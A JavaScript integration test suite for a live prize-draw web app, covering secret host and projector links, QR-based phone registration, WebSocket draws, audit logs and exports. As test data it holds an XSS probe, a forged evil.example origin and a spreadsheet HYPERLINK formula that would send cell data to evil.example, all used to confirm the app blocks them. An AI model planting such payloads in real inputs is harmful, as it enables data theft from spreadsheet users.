import { test, before, after, describe } from 'node:test';
import assert from 'node:assert/strict';
import WebSocket from 'ws';
import { CREATE_KEY, client, openSocket, sleep, startWorker } from './harness.js';

let w;
before(async () => {
  w = await startWorker();
}, { timeout: 120_000 });
after(async () => {
  await w?.stop();
});

// ---------------------------------------------------------------- helpers

async function newEvent() {
  const c = client(w.base);
  const r = await c.req('POST', '/new', { headers: { Authorization: `Bearer ${CREATE_KEY}`, Accept: 'application/json' } });
  assert.equal(r.status, 201, r.text);
  const { eventId, hostUrl, screenUrl } = r.json;
  const host = client(w.base);
  const screen = client(w.base);
  const hostPath = new URL(hostUrl).pathname;
  const screenPath = new URL(screenUrl).pathname;
  assert.equal((await host.get(hostPath)).status, 302);
  assert.equal((await screen.get(screenPath)).status, 302);
  return { id: eventId, host, screen, hostPath, screenPath };
}

const qrToken = async (ev) => (await ev.screen.get(`/api/${ev.id}/state?role=screen`)).json.qr.token;

async function newPhone(ev) {
  const p = client(w.base);
  const r = await p.get(`/j/${ev.id}?t=${await qrToken(ev)}`);
  assert.equal(r.status, 302);
  assert.equal(r.headers.get('location'), `/j/${ev.id}`);
  return p;
}

const registerAs = (ev, phone, name, empId, division = 'OR') =>
  phone.post(`/api/${ev.id}/register`, { name, empId, division });

const hostCmd = (ev, cmd, body = {}) => ev.host.post(`/api/${ev.id}/host/${cmd}`, body);

async function hostState(ev) {
  return (await ev.host.get(`/api/${ev.id}/state?role=host`)).json;
}

// ----------------------------------------------------------------- tests

describe('creating an event and the secret links', () => {
  test('/new needs the create key', async () => {
    const c = client(w.base);
    assert.equal((await c.get('/new')).status, 200);
    assert.equal((await c.req('POST', '/new', { headers: { Authorization: 'Bearer wrong-key-wrong-key' } })).status, 401);
    assert.equal((await c.req('POST', '/new', { json: { name: 'x' } })).status, 401);
    assert.equal((await c.req('POST', '/new', { json: { key: 'nope' } })).status, 401);
    const ok = await c.req('POST', '/new', { json: { key: CREATE_KEY, name: 'Friday Draw' }, headers: { Accept: 'application/json' } });
    assert.equal(ok.status, 201);
    assert.match(ok.json.eventId, /^[A-Za-z0-9_-]{12}$/);
  });

  test('the form post shows both links once, with the name escaped', async () => {
    const c = client(w.base);
    const r = await c.req('POST', '/new', {
      body: new URLSearchParams({ key: CREATE_KEY, name: '<script>alert(1)</script>' }).toString(),
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    });
    assert.equal(r.status, 201);
    assert.ok(!r.text.includes('<script>alert(1)</script>'));
    assert.match(r.text, /&lt;script&gt;/);
    assert.match(r.text, /\/h\/[A-Za-z0-9_-]{12}\/[A-Za-z0-9_-]{43}/);
    assert.match(r.text, /\/s\/[A-Za-z0-9_-]{12}\/[A-Za-z0-9_-]{43}/);
  });

  test('a secret link becomes an HttpOnly cookie and the token leaves the URL', async () => {
    const c = client(w.base);
    const created = (await c.req('POST', '/new', { headers: { Authorization: `Bearer ${CREATE_KEY}`, Accept: 'application/json' } })).json;
    const hostPath = new URL(created.hostUrl).pathname;
    const r = await c.get(hostPath);
    assert.equal(r.status, 302);
    assert.equal(r.headers.get('location'), `/h/${created.eventId}`);
    const cookie = r.headers.getSetCookie()[0];
    assert.match(cookie, /HttpOnly/);
    assert.match(cookie, /SameSite=Strict/);
    assert.match(cookie, /Path=\//);
    assert.ok(!r.headers.get('location').includes(hostPath.split('/').pop()), 'token must not be in the redirect target');
  });

  test('wrong, swapped and unknown links are 404, never an oracle', async () => {
    const ev = await newEvent();
    const c = client(w.base);
    const token = ev.hostPath.split('/').pop();
    assert.equal((await c.get(`/h/${ev.id}/${token}x`)).status, 404);
    assert.equal((await c.get(`/s/${ev.id}/${token}`)).status, 404, 'a host token is not a screen token');
    assert.equal((await c.get(`/h/zzzzzzzzzzzz/${token}`)).status, 404, 'unknown event');
    assert.equal((await c.get(`/h/short/${token}`)).status, 404, 'malformed event id');
    assert.equal(c.jar.cookies.size, 0);
  });

  test('host and screen cookies are not interchangeable', async () => {
    const ev = await newEvent();
    assert.equal((await ev.host.get(`/api/${ev.id}/state?role=host`)).status, 200);
    assert.equal((await ev.screen.get(`/api/${ev.id}/state?role=screen`)).status, 200);
    assert.equal((await ev.host.get(`/api/${ev.id}/state?role=screen`)).status, 401);
    assert.equal((await ev.screen.get(`/api/${ev.id}/state?role=host`)).status, 401);
    assert.equal((await client(w.base).get(`/api/${ev.id}/state?role=host`)).status, 401);
    assert.equal((await ev.screen.post(`/api/${ev.id}/host/lock`, {})).status, 401, 'the projector cannot lock');
  });

  test('page shells need no cookie, carry no secrets, and have a strict CSP', async () => {
    const ev = await newEvent();
    const c = client(w.base);
    for (const p of [`/h/${ev.id}`, `/s/${ev.id}`, `/j/${ev.id}`, `/j/${ev.id}?e=expired`]) {
      const r = await c.get(p);
      assert.equal(r.status, 200, p);
      assert.match(r.headers.get('content-type'), /text\/html/);
      assert.match(r.headers.get('content-security-policy'), /script-src 'self'/);
      assert.equal(r.headers.get('x-content-type-options'), 'nosniff');
      assert.equal(r.headers.get('referrer-policy'), 'no-referrer');
      assert.equal(r.headers.get('cache-control'), 'no-store');
    }
    assert.equal((await c.get('/ui.css')).status, 200);
    // The QR encoder is a same-origin ES module: it must be served as JavaScript for script-src 'self'.
    const qrJs = await c.get('/qr.js');
    assert.equal(qrJs.status, 200);
    assert.match(qrJs.headers.get('content-type'), /javascript/);
    assert.equal(qrJs.headers.get('x-content-type-options'), 'nosniff');
    assert.match(qrJs.text, /export function encode\(/);
    assert.match(qrJs.headers.get('content-security-policy'), /script-src 'self'/);
    // A direct hit on a static page (bypassing /h, /s, /j) is covered as well.
    for (const direct of ['/join', '/host', '/screen']) {
      const r = await c.get(direct);
      assert.equal(r.status, 200, direct);
      assert.match(r.headers.get('content-security-policy'), /default-src 'none'/, direct);
    }
    assert.equal((await c.get('/nothing-here.js')).status, 404);
  });

  test('API responses are never cached and malformed event ids are rejected', async () => {
    const ev = await newEvent();
    const r = await ev.host.get(`/api/${ev.id}/state?role=host`);
    assert.equal(r.headers.get('cache-control'), 'no-store');
    assert.equal((await client(w.base).get('/api/short/state?role=host')).status, 404);
    assert.equal((await client(w.base).get('/api/zzzzzzzzzzzz/state?role=host')).status, 404);
  });
});

describe('scanning and registering', () => {
  test('a stale or missing QR token is turned away and buys nothing', async () => {
    const ev = await newEvent();
    const c = client(w.base);
    for (const q of ['?t=not-a-real-token', '?t=']) {
      const r = await c.get(`/j/${ev.id}${q}`);
      assert.equal(r.status, 302);
      assert.equal(r.headers.get('location'), `/j/${ev.id}?e=expired`);
    }
    assert.equal(c.jar.cookies.size, 0);
    assert.equal((await registerAs(ev, c, 'Mark Ross', '00002991')).status, 401);
  });

  test('without any override the QR code is set to change every 2 minutes (a scan valid for 2-4)', async () => {
    const ev = await newEvent();
    const state = (await ev.screen.get(`/api/${ev.id}/state?role=screen`)).json;
    assert.equal(state.qr.rotateMs, 120_000);
    // The token minted at creation is still accepted well past the old 60-second limit.
    const p = client(w.base);
    assert.equal((await p.get(`/j/${ev.id}?t=${state.qr.token}`)).headers.get('location'), `/j/${ev.id}`);
  });

  test('a fresh scan gives a device cookie and a ticket; registration works', async () => {
    const ev = await newEvent();
    const p = await newPhone(ev);
    assert.ok([...p.jar.cookies.keys()].some((k) => k.startsWith('wow_d_')));
    assert.ok([...p.jar.cookies.keys()].some((k) => k.startsWith('wow_t_')));
    const r = await registerAs(ev, p, '  Mark   Ross ', ' 00002991 ', 'OR');
    assert.equal(r.status, 201, r.text);
    assert.deepEqual(r.json.entry.name, 'Mark Ross');
    assert.equal(r.json.entry.label, 'Mark R.');
    assert.ok(!r.text.includes('00002991'), 'the response never echoes the ID');
  });

  test('the Employee ID keeps its leading zeros end to end', async () => {
    const ev = await newEvent();
    const p = await newPhone(ev);
    await registerAs(ev, p, 'Mark Ross', '00002991');
    const me = await p.get(`/api/${ev.id}/me`);
    assert.equal(me.json.entry.empId, '00002991');
    const hs = await hostState(ev);
    assert.equal(hs.view.entries[0].empId, '00002991');
    assert.equal(typeof hs.view.entries[0].empId, 'string');
  });

  test('a phone can read back only its own entry', async () => {
    const ev = await newEvent();
    const a = await newPhone(ev);
    const b = await newPhone(ev);
    await registerAs(ev, a, 'Mark Ross', '00002991');
    assert.equal((await b.get(`/api/${ev.id}/me`)).json.entry, null);
    assert.equal((await client(w.base).get(`/api/${ev.id}/me`)).status, 401);
  });

  test('one entry per ID, one per device', async () => {
    const ev = await newEvent();
    const a = await newPhone(ev);
    const b = await newPhone(ev);
    assert.equal((await registerAs(ev, a, 'Mark Ross', '00002991')).status, 201);
    const dupId = await registerAs(ev, b, 'Someone Else', '00002991');
    assert.equal(dupId.status, 409);
    assert.equal(dupId.json.error, 'emp_id_taken');
    const second = await registerAs(ev, a, 'Mark Again', '11111111');
    assert.equal(second.status, 409);
    assert.equal(second.json.error, 'device_has_entry');
  });

  test('bad input is rejected with field errors', async () => {
    const ev = await newEvent();
    const p = await newPhone(ev);
    const num = await p.post(`/api/${ev.id}/register`, { name: 'Mark', empId: 2991, division: 'OR' });
    assert.equal(num.status, 422);
    assert.equal(num.json.fields.empId, 'emp_id_not_text');
    const bad = await p.post(`/api/${ev.id}/register`, { name: '', empId: '1234567', division: 'Cardiology' });
    assert.equal(bad.status, 422);
    assert.deepEqual(bad.json.fields, { name: 'name_required', empId: 'emp_id_invalid', division: 'division_invalid' });
    const idAsName = await registerAs(ev, p, '00002991', '00002991');
    assert.equal(idAsName.json.fields.name, 'name_looks_like_id');
    assert.equal((await p.post(`/api/${ev.id}/register`, [1, 2])).status, 400);
    assert.equal((await p.req('POST', `/api/${ev.id}/register`, { body: '{nope', headers: { 'Content-Type': 'application/json' } })).status, 400);
  });

  test('bodies over 2 KB are refused', async () => {
    const ev = await newEvent();
    const p = await newPhone(ev);
    const r = await p.post(`/api/${ev.id}/register`, { name: 'x'.repeat(3000), empId: '00002991', division: 'OR' });
    assert.equal(r.status, 413);
  });

  test('a forged ticket or cross-site origin is refused', async () => {
    const ev = await newEvent();
    const p = await newPhone(ev);
    const ticketName = [...p.jar.cookies.keys()].find((k) => k.startsWith('wow_t_'));
    const good = p.jar.cookies.get(ticketName);
    p.jar.cookies.set(ticketName, good.slice(0, -1) + (good.endsWith('A') ? 'B' : 'A'));
    assert.equal((await registerAs(ev, p, 'Mark Ross', '00002991')).status, 401);
    p.jar.cookies.set(ticketName, good);
    const cross = await p.post(`/api/${ev.id}/register`, { name: 'Mark Ross', empId: '00002991', division: 'OR' }, { origin: 'https://evil.example' });
    assert.equal(cross.status, 403);
    assert.equal((await registerAs(ev, p, 'Mark Ross', '00002991')).status, 201, 'the real request still works');
  });

  test('a device can fix its own entry until lock, then it is frozen', async () => {
    const ev = await newEvent();
    const p = await newPhone(ev);
    await registerAs(ev, p, 'Mark Rosss', '00002991', 'OR');
    const fix = await p.post(`/api/${ev.id}/edit`, { name: 'Mark Ross', empId: '00002991', division: 'Inpatient' });
    assert.equal(fix.status, 200, fix.text);
    assert.equal(fix.json.entry.division, 'Inpatient');
    assert.equal((await p.get(`/api/${ev.id}/me`)).json.entry.name, 'Mark Ross');
    assert.equal((await client(w.base).post(`/api/${ev.id}/edit`, { name: 'x', empId: '00002991', division: 'OR' })).status, 401);
    assert.equal((await hostCmd(ev, 'lock')).status, 200);
    const late = await p.post(`/api/${ev.id}/edit`, { name: 'Changed', empId: '00002991', division: 'OR' });
    assert.equal(late.status, 409);
    assert.equal(late.json.error, 'registration_closed');
  });

  test('registration spam from one device is rate limited', async () => {
    const ev = await newEvent();
    const p = await newPhone(ev);
    const statuses = [];
    for (let i = 0; i < 14; i++) statuses.push((await p.post(`/api/${ev.id}/register`, { name: '', empId: '1', division: 'x' })).status);
    assert.ok(statuses.slice(0, 10).every((s) => s === 422), statuses.join());
    assert.ok(statuses.slice(10).every((s) => s === 429), statuses.join());
  });
});

describe('ID squatting', () => {
  test('host removes the squatter, the device is banned, the real owner registers', async () => {
    const ev = await newEvent();
    const squatter = await newPhone(ev);
    const owner = await newPhone(ev);
    const sq = await registerAs(ev, squatter, 'Squatter Sam', '00002991');
    assert.equal(sq.status, 201);
    assert.equal((await registerAs(ev, owner, 'Mark Ross', '00002991')).json.error, 'emp_id_taken');

    assert.equal((await hostCmd(ev, 'remove', { entryId: sq.json.entry.id, reason: '' })).status, 400);
    const removed = await hostCmd(ev, 'remove', { entryId: sq.json.entry.id, reason: 'ID checked at the door: not theirs' });
    assert.equal(removed.status, 200, removed.text);

    assert.equal((await registerAs(ev, owner, 'Mark Ross', '00002991')).status, 201);
    const back = await registerAs(ev, squatter, 'Sam Again', '55555555');
    assert.equal(back.status, 403);
    assert.equal(back.json.error, 'device_banned');
    assert.equal((await squatter.get(`/api/${ev.id}/me`)).json.banned, true);

    const audit = (await ev.host.get(`/api/${ev.id}/audit`)).json;
    assert.deepEqual(
      audit.records.map((r) => r.type),
      ['event_created', 'registered', 'removed', 'device_banned', 'registered'],
    );
    assert.equal(audit.chain.ok, true);
  });
});

describe('a full draw, live over WebSockets', () => {
  test('lock, spin, reveal, no-show, re-draw, confirm, finish; IDs never reach the room', { timeout: 120_000 }, async () => {
    const ev = await newEvent();
    const people = [
      ['Mark Ross', '00002991', 'OR'],
      ['Priya Nair', '00000042', 'CSSR'],
      ['Tom Baker', '12345678', 'Warehouse'],
    ];
    const screenWs = openSocket(w.base, `/api/${ev.id}/ws?role=screen`, ev.screen.jar);
    const hostWs = openSocket(w.base, `/api/${ev.id}/ws?role=host`, ev.host.jar);
    await Promise.all([screenWs.opened, hostWs.opened]);
    const first = await screenWs.waitFor((m) => m.t === 'snapshot');
    assert.equal(first.role, 'screen');
    assert.ok(first.qr?.token, 'the projector gets the QR token');

    const phones = [];
    for (const [name, empId, division] of people) {
      const p = await newPhone(ev);
      assert.equal((await registerAs(ev, p, name, empId, division)).status, 201);
      const sock = openSocket(w.base, `/api/${ev.id}/ws?role=phone`, p.jar);
      await sock.opened;
      phones.push({ p, sock });
    }
    const filled = await screenWs.waitFor((m) => m.t === 'snapshot' && m.view.registeredCount === 3);
    assert.deepEqual(filled.view.entries.map((e) => e.label), ['Mark R.', 'Priya N.', 'Tom B.']);
    assert.ok(filled.view.entries.every((e) => e.name && !('empId' in e)));

    // Lock
    assert.equal((await hostCmd(ev, 'lock')).status, 200);
    const locked = await screenWs.waitFor((m) => m.t === 'snapshot' && m.view.phase === 'LOCKED');
    assert.equal(locked.qr, null, 'no QR once locked');
    assert.match(locked.view.listHash, /^[0-9a-f]{64}$/);
    assert.deepEqual([...locked.view.entries.map((e) => e.slot)].sort(), [0, 1, 2]);
    // Nobody can join after lock, with a still-valid ticket or a fresh scan.
    const latecomer = client(w.base);
    assert.equal((await latecomer.get(`/j/${ev.id}?t=anything`)).headers.get('location'), `/j/${ev.id}?e=closed`);
    assert.equal((await registerAs(ev, phones[0].p, 'Late Larry', '99999999')).status, 409);
    assert.equal((await hostCmd(ev, 'unlock')).status, 200, 'unlock is fine before the first draw');
    assert.equal((await hostCmd(ev, 'lock')).status, 200);
    await sleep(300);
    const relocked = screenWs.messages.filter((m) => m.t === 'snapshot').at(-1);
    assert.equal(relocked.view.phase, 'LOCKED');

    // Spin 1
    const spin1 = await hostCmd(ev, 'spin');
    assert.equal(spin1.status, 200, spin1.text);
    const d1 = spin1.json.draw;
    const startScreen = await screenWs.waitFor((m) => m.t === 'draw_start');
    const startHost = await hostWs.waitFor((m) => m.t === 'draw_start');
    for (const s of [startScreen, startHost]) {
      assert.equal(s.winnerSlot, d1.winnerIndex);
      assert.equal(s.n, 1);
      assert.equal(s.poolSize, 3);
      assert.equal(s.durationMs, 8000);
      assert.equal(s.startAt - s.serverTime, 1500);
      assert.ok(s.u >= 0.1 && s.u <= 0.9 && s.spins >= 5 && s.spins <= 8);
    }
    assert.equal(relocked.view.entries[d1.winnerIndex].id, d1.entryId, 'the animation target is the server pick');
    assert.ok(phones.every(({ sock }) => !sock.messages.some((m) => m.t === 'draw_start')), 'phones are never told the draw');

    // Re-rolling is impossible while the draw is open.
    const reroll = await hostCmd(ev, 'spin');
    assert.equal(reroll.status, 409);
    assert.equal(reroll.json.error, 'draw_pending');
    assert.equal((await hostCmd(ev, 'unlock')).status, 409);
    assert.equal((await hostCmd(ev, 'resolve', { resolution: 'no_show' })).status, 400);
    assert.equal((await hostCmd(ev, 'resolve', { resolution: 'skip' })).status, 400);

    // Phones learn the winner only when the animation is over.
    await sleep(1500);
    assert.ok(phones.every(({ sock }) => sock.messages.every((m) => !m.view?.pendingWinner)), 'no spoiler during the spin');
    const revealed = await Promise.all(phones.map(({ sock }) => sock.waitFor((m) => m.view?.pendingWinner, 20_000)));
    for (const r of revealed) {
      assert.equal(r.view.pendingWinner.name, d1.name);
      assert.ok(r.serverTime >= startScreen.startAt + 8000 - 100, 'revealed at the end of the animation');
    }

    // No-show, then re-draw
    const noShow = await hostCmd(ev, 'resolve', { resolution: 'no_show', reason: 'not in the room' });
    assert.equal(noShow.status, 200, noShow.text);
    assert.equal(noShow.json.phase, 'LOCKED');
    const spin2 = await hostCmd(ev, 'spin');
    assert.equal(spin2.status, 200);
    assert.notEqual(spin2.json.draw.entryId, d1.entryId, 'the no-show is out of the pool');
    assert.equal(spin2.json.draw.poolSize, 2);
    assert.equal((await hostCmd(ev, 'resolve', { resolution: 'confirmed' })).status, 200);

    const spin3 = await hostCmd(ev, 'spin');
    assert.equal(spin3.json.draw.poolSize, 1);
    const done = await hostCmd(ev, 'resolve', { resolution: 'confirmed' });
    assert.equal(done.json.phase, 'FINISHED');
    assert.equal((await hostCmd(ev, 'spin')).status, 409);
    const ids = new Set([d1.entryId, spin2.json.draw.entryId, spin3.json.draw.entryId]);
    assert.equal(ids.size, 3, 'nobody is drawn twice');

    // The audit log: verifiable, complete, and free of Employee IDs.
    const audit = (await ev.host.get(`/api/${ev.id}/audit`)).json;
    assert.equal(audit.chain.ok, true);
    const types = audit.records.map((r) => r.type);
    assert.deepEqual(types.filter((t) => t === 'draw').length, 3);
    assert.deepEqual(types.filter((t) => t === 'resolved').length, 3);
    assert.ok(types.includes('unlocked'));
    const resolved = audit.records.filter((r) => r.type === 'resolved');
    assert.equal(resolved[0].payload.resolution, 'no_show');
    assert.equal(resolved[0].payload.reason, 'not in the room');

    await sleep(300);
    const publicText = JSON.stringify([screenWs.messages, ...phones.map((x) => x.sock.messages), audit]);
    for (const [, id] of people) assert.ok(!publicText.includes(id), `Employee ID ${id} leaked to the room`);
    assert.ok(JSON.stringify(hostWs.messages).includes('00002991'), 'the host does see IDs (control)');
    assert.equal(screenWs.messages.at(-1).view.phase, 'FINISHED');
    for (const s of [screenWs, hostWs, ...phones.map((x) => x.sock)]) s.close();
  });
});

describe('host controls', () => {
  test('divisions: editable before lock, server-enforced, not droppable while in use', async () => {
    const ev = await newEvent();
    const p = await newPhone(ev);
    await registerAs(ev, p, 'Mark Ross', '00002991', 'OR');
    const inUse = await hostCmd(ev, 'divisions', { divisions: ['CSSR', 'Inpatient'] });
    assert.equal(inUse.status, 409);
    assert.deepEqual(inUse.json.divisions, ['OR']);
    assert.equal((await hostCmd(ev, 'divisions', { divisions: [] })).status, 400);
    const ok = await hostCmd(ev, 'divisions', { divisions: ['OR', 'Float Pool'] });
    assert.equal(ok.status, 200);
    const q = await newPhone(ev);
    assert.equal((await registerAs(ev, q, 'Priya Nair', '00000042', 'CSSR')).json.fields.division, 'division_invalid');
    assert.equal((await registerAs(ev, q, 'Priya Nair', '00000042', 'Float Pool')).status, 201);
    await hostCmd(ev, 'lock');
    assert.equal((await hostCmd(ev, 'divisions', { divisions: ['OR'] })).status, 409);
  });

  test('unlock restarts the QR so people can join again', async () => {
    const ev = await newEvent();
    const a = await newPhone(ev);
    await registerAs(ev, a, 'Mark Ross', '00002991');
    await hostCmd(ev, 'lock');
    assert.equal((await ev.screen.get(`/api/${ev.id}/state?role=screen`)).json.qr, null);
    await hostCmd(ev, 'unlock');
    const b = await newPhone(ev);
    assert.equal((await registerAs(ev, b, 'Priya Nair', '00000042')).status, 201);
  });

  test('rotating the host link kills the old host and projector links and keeps phones connected', async () => {
    const ev = await newEvent();
    const p = await newPhone(ev);
    await registerAs(ev, p, 'Mark Ross', '00002991');
    const screenWs = openSocket(w.base, `/api/${ev.id}/ws?role=screen`, ev.screen.jar);
    const hostWs = openSocket(w.base, `/api/${ev.id}/ws?role=host`, ev.host.jar);
    const phoneWs = openSocket(w.base, `/api/${ev.id}/ws?role=phone`, p.jar);
    // A host socket that never says anything (the awkward case for the runtime's close handling).
    const silentHostWs = openSocket(w.base, `/api/${ev.id}/ws?role=host`, ev.host.jar);
    await Promise.all([screenWs.opened, hostWs.opened, phoneWs.opened, silentHostWs.opened]);
    // Real clients ping on connect (clock sync), so these do too.
    for (const s of [screenWs, hostWs, phoneWs]) {
      s.send({ t: 'ping', c: 1 });
      await s.waitFor((m) => m.t === 'pong');
    }
    const silentBefore = silentHostWs.messages.length;

    const oldHostCookies = new Map(ev.host.jar.cookies);
    const r = await hostCmd(ev, 'rotate-link');
    assert.equal(r.status, 200, r.text);
    assert.equal(r.json.epoch, 1);
    assert.notEqual(r.json.hostPath, ev.hostPath);

    assert.equal(await screenWs.waitClosed(), 4001);
    assert.equal(await hostWs.waitClosed(), 4001);
    assert.equal(phoneWs.closedCode(), null, 'phones stay connected');

    const stale = client(w.base);
    for (const [k, v] of oldHostCookies) stale.jar.cookies.set(k, v);
    assert.equal((await stale.get(`/api/${ev.id}/state?role=host`)).status, 401, 'old host cookie is dead');
    assert.equal((await stale.get(ev.hostPath)).status, 404, 'old host link is dead');
    assert.equal((await ev.screen.get(`/api/${ev.id}/state?role=screen`)).status, 401, 'old projector cookie is dead');
    assert.equal((await hostState(ev)).role, 'host', 'the rotating host stays signed in via the fresh cookie');

    const fresh = client(w.base);
    assert.equal((await fresh.get(r.json.screenPath)).status, 302);
    const freshState = await fresh.get(`/api/${ev.id}/state?role=screen`);
    assert.equal(freshState.status, 200);

    // The security property: after rotation the OLD sockets receive nothing more,
    // whether or not the runtime delivers our close frame.
    const newHostWs = openSocket(w.base, `/api/${ev.id}/ws?role=host`, ev.host.jar);
    await newHostWs.opened;
    const q = client(w.base);
    assert.equal((await q.get(`/j/${ev.id}?t=${freshState.json.qr.token}`)).status, 302);
    assert.equal((await registerAs(ev, q, 'Priya Nair', '00000042', 'CSSR')).status, 201);
    const pushed = await newHostWs.waitFor((m) => m.t === 'snapshot' && m.view.registeredCount === 2);
    assert.ok(pushed.view.entries.some((e) => e.empId === '00000042'), 'the new host socket sees the new entry');
    await sleep(500);
    assert.equal(silentHostWs.messages.length, silentBefore, 'a stale host socket received data after the rotation');
    assert.ok(!JSON.stringify(silentHostWs.messages.slice(silentBefore)).includes('00000042'));
    for (const s of [phoneWs, newHostWs]) s.close();
  });

  test('export includes IDs and a verifying chain; unknown commands are 404', async () => {
    const ev = await newEvent();
    const p = await newPhone(ev);
    await registerAs(ev, p, 'Mark Ross', '00002991');
    const x = await ev.host.get(`/api/${ev.id}/host/export`);
    assert.equal(x.status, 200);
    assert.match(x.headers.get('content-disposition'), /attachment/);
    assert.equal(x.json.event.entries[0].empId, '00002991');
    assert.equal(x.json.chain.ok, true);
    assert.equal((await hostCmd(ev, 'make-me-winner')).status, 404);
    assert.equal((await ev.host.get(`/api/${ev.id}/host/lock`)).status, 404, 'commands are POST only');
  });

  test('the spreadsheet export: host only, safe against formula injection, leading zeros kept', async () => {
    const ev = await newEvent();
    const a = await newPhone(ev);
    const b = await newPhone(ev);
    await registerAs(ev, a, '=HYPERLINK("http://evil.example/?"&A2,"click")', '00002991');
    await registerAs(ev, b, '+1+1 Priya', '00000042', 'CSSR');

    // Only the host may download it.
    const people = `/api/${ev.id}/host/export?format=csv&sheet=people`;
    assert.equal((await client(w.base).get(people)).status, 401);
    assert.equal((await ev.screen.get(people)).status, 401, 'the projector cannot download it');
    assert.equal((await a.get(people)).status, 401, 'a phone cannot download it');

    const r = await ev.host.get(people);
    assert.equal(r.status, 200);
    assert.equal(r.headers.get('content-type'), 'text/csv; charset=utf-8');
    assert.match(r.headers.get('content-disposition'), new RegExp(`attachment; filename="wheel-of-who-${ev.id}-people\\.csv"`));
    assert.equal(r.headers.get('cache-control'), 'no-store');
    assert.equal(r.headers.get('x-content-type-options'), 'nosniff');
    // (fetch's text() strips a byte order mark when decoding, so look at the raw bytes.)
    const raw = new Uint8Array(await (await fetch(w.base + people, { headers: { Cookie: ev.host.jar.header() } })).arrayBuffer());
    assert.deepEqual([...raw.slice(0, 3)], [0xef, 0xbb, 0xbf], 'a byte order mark, so Excel reads it as UTF-8');
    assert.ok(r.text.includes('"=""00002991"""'), 'the ID is a formula that yields text, so the zeros survive');
    assert.ok(r.text.includes('"=""00000042"""'));
    // The hostile names are inert: they begin with an apostrophe inside quotes, never with a live "=" or "+".
    assert.ok(r.text.includes(`"'=HYPERLINK(""http://evil.example/?""&A2,""click"")"`), r.text);
    assert.ok(r.text.includes(`"'+1+1 Priya"`));
    assert.ok(!/(^|,)"[=+\-@]/.test(r.text.replace(/"=""[0-9]{8}"""/g, '')), 'no cell begins with a live formula character');

    const draws = await ev.host.get(`/api/${ev.id}/host/export?format=csv&sheet=draws`);
    assert.equal(draws.status, 200);
    assert.match(draws.headers.get('content-disposition'), /-draws\.csv/);
    assert.equal((await ev.host.get(`/api/${ev.id}/host/export?format=csv&sheet=secrets`)).status, 400);
    assert.equal((await ev.host.get(`/api/${ev.id}/host/export?format=xml`)).status, 400);
    assert.equal((await ev.host.get(`/api/${ev.id}/host/export`)).json.event.entries.length, 2, 'the JSON export is unchanged');
  });

  test('purge needs a typed confirmation, wipes everything, and closes the event', async () => {
    const ev = await newEvent();
    const p = await newPhone(ev);
    await registerAs(ev, p, 'Mark Ross', '00002991');
    const screenWs = openSocket(w.base, `/api/${ev.id}/ws?role=screen`, ev.screen.jar);
    await screenWs.opened;
    screenWs.send({ t: 'ping', c: 1 });
    await screenWs.waitFor((m) => m.t === 'pong');

    assert.equal((await hostCmd(ev, 'purge')).status, 400);
    assert.equal((await hostCmd(ev, 'purge', { confirm: 'delete' })).status, 400);
    assert.equal((await hostCmd(ev, 'purge', { confirm: 'yes' })).status, 400);
    assert.equal((await hostState(ev)).view.registeredCount, 1, 'still there after refused attempts');

    const done = await hostCmd(ev, 'purge', { confirm: 'DELETE' });
    assert.equal(done.status, 200, done.text);
    assert.deepEqual(done.json.purged, { entries_deleted: 1, draws_deleted: 0 });
    assert.equal(await screenWs.waitClosed(), 1000);
    assert.ok(screenWs.messages.some((m) => m.t === 'purged'));

    const after = await ev.host.get(`/api/${ev.id}/host/export`);
    assert.equal(after.json.event.phase, 'PURGED');
    assert.deepEqual(after.json.event.entries, []);
    assert.deepEqual(after.json.audit.map((r) => r.type), ['purged']);
    assert.ok(!after.text.includes('00002991') && !after.text.includes('Mark Ross'));
    assert.equal((await p.get(`/api/${ev.id}/me`)).json.entry, null);
    assert.equal((await registerAs(ev, p, 'Mark Ross', '00002991')).status, 410);
    assert.equal((await client(w.base).get(`/j/${ev.id}?t=x`)).headers.get('location'), `/j/${ev.id}?e=closed`);
  });
});

describe('websocket protocol', () => {
  test('connecting needs the right cookie for the role', async () => {
    const ev = await newEvent();
    const p = await newPhone(ev);
    const attempt = (path, jar, opts) => openSocket(w.base, path, jar, opts).opened.then(() => 'open', (e) => e.status);
    assert.equal(await attempt(`/api/${ev.id}/ws?role=host`, client(w.base).jar), 401);
    assert.equal(await attempt(`/api/${ev.id}/ws?role=host`, ev.screen.jar), 401);
    assert.equal(await attempt(`/api/${ev.id}/ws?role=screen`, p.jar), 401);
    assert.equal(await attempt(`/api/${ev.id}/ws?role=phone`, ev.host.jar), 401, 'a host cookie is not a device cookie');
    assert.equal(await attempt(`/api/${ev.id}/ws?role=phone`, p.jar), 'open');
    assert.equal(await attempt(`/api/${ev.id}/ws?role=nobody`, ev.host.jar), 401);
    assert.equal(await attempt(`/api/${ev.id}/ws?role=host`, ev.host.jar, { headers: { Origin: 'https://evil.example' } }), 403);
    assert.equal((await ev.host.get(`/api/${ev.id}/ws?role=host`)).status, 426, 'plain GET is not an upgrade');
  });

  test('ping/pong for clock sync, and resync on request', async () => {
    const ev = await newEvent();
    const s = openSocket(w.base, `/api/${ev.id}/ws?role=host`, ev.host.jar);
    await s.opened;
    await s.waitFor((m) => m.t === 'snapshot');
    const sent = Date.now();
    s.send({ t: 'ping', c: sent });
    const pong = await s.waitFor((m) => m.t === 'pong');
    assert.equal(pong.c, sent);
    assert.ok(Math.abs(pong.s - sent) < 5000);
    const before = s.messages.length;
    s.send({ t: 'snapshot' });
    await s.waitFor((m) => m.t === 'snapshot' && s.messages.indexOf(m) >= before);
    s.send('not json');
    s.send({ t: 'something-else' });
    s.send({ t: 'ping', c: 'x' });
    assert.equal((await s.waitFor((m) => m.t === 'pong' && m.c === null)).t, 'pong', 'the socket survived junk input');
    s.close();
  });

  test('oversized messages close the socket', async () => {
    const ev = await newEvent();
    const s = openSocket(w.base, `/api/${ev.id}/ws?role=host`, ev.host.jar);
    await s.opened;
    s.send('x'.repeat(1000));
    await sleep(500);
    assert.equal(s.closedCode(), 1009);
  });

  test('a flood of messages closes the socket', async () => {
    const ev = await newEvent();
    const s = openSocket(w.base, `/api/${ev.id}/ws?role=host`, ev.host.jar);
    await s.opened;
    for (let i = 0; i < 80; i++) s.send({ t: 'ping', c: i });
    await sleep(800);
    assert.equal(s.closedCode(), 1008);
  });
});
